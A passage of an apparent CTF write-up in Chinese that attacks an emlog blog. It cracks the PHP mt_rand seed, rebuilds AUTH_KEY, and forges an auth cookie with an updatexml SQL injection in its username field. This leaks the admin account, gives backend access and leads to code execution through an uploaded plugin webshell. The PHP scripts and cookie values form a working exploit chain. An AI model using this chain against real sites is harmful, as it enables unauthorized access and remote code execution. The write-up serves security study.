./php_mt_seed 0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0  0 0 0 0 43 43 0 61 1 1 0 61 26 26 0 61 48 48 0 61 21 21 0 61 39 39 0 61 35 35 0 61 51 51 0 61 57 57 0 61 50 50 0 61 38 38 0 61 4 4 0 61 51 51 0 61 37 37 0 61 32 32 0 61 38 38 0 61 17 17 0 61 57 57 0 61 58 58 0 61 11 11 0 61 5 5 0 61 9 9 0 61 47 47 0 61 0 0 0 61 11 11 0 61 40 40 0 61 55 55 0 61 24 24 0 61 16 16 0 61 50 50 0 61 11 11 0 61 17 17 0 61
```

得到随机数种子：`2430606281`

![image-20250210140244890](./images/16.webp)

然后就可以获取AUTH_KEY了：

```php
<?php
function getRandStr($length = 12, $special_chars = true, $numeric_only = false)
{
    if ($numeric_only) {
        $chars = '0123456789';
    } else {
        $chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
        if ($special_chars) {
            $chars .= '!@#$%^&*()';
        }
    }
    $randStr = '';
    $chars_length = strlen($chars);
    for ($i = 0; $i < $length; $i++) {
        $randStr .= substr($chars, mt_rand(0, $chars_length - 1), 1);
    }
    return $randStr;
}
mt_srand(2430606281);
echo getRandStr(32);
```

AUTH_KEY = `yxuzKkM2QC8L8WLPFvawb(mI4R&NglOA`+md5(getUA())

UA头在哪呢？在第一篇文章里：

![image-20250210141737156](./images/17.webp)

```apache
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
```

所以全部的AUTH_KEY = `yxuzKkM2QC8L8WLPFvawb(mI4R&NglOA558fb80a37ff0f45d5abbc907683fc02`

写个脚本生成我们需要的cookie：

```php
<?php
function emHash($data)
{
    return hash_hmac('md5', $data, "yxuzKkM2QC8L8WLPFvawb(mI4R&NglOA558fb80a37ff0f45d5abbc907683fc02");
}

$expiration = 1000000000;
$username = "x' and updatexml(1,concat(0x7e,(select(substr(username,1,16))from(emlog_user)),0x7e),1) #";
$key = emHash($username . '|' . $expiration);
$hash = hash_hmac('md5', $username . '|' . $expiration, $key);

$cookie = $username . '|' . $expiration . '|' . $hash;
echo $cookie;
```

别忘了cookie的名字为`EM_AUTHCOOKIE_RbAWvNJZ5YMeZLGMr56lfjValO3yqYlr`

![image-20250210151701469](./images/18.webp)

由于报错注入的长度限制，需要注入两次。爆出一个用户名为：`1QXgVCpRbGseY_UA6DPDV1K8XOCZHUxm`

```apache
EM_AUTHCOOKIE_RbAWvNJZ5YMeZLGMr56lfjValO3yqYlr=1QXgVCpRbGseY_UA6DPDV1K8XOCZHUxm|0|24bfcd1c52901da1990bace5424893c1
```

这就是最终的cookie，成功进入后台。

![image-20250210152050162](./images/19.webp)

在插件这一栏，可以上传插件，我们写一个恶意插件。

在123文件夹内，第一个插件本体是一句话木马。

![image-20250210153134950](./images/20.webp)

上传上去后，访问/content/plugins/123/123.php即可rce

![image-20250210153056281](./images/21.webp)
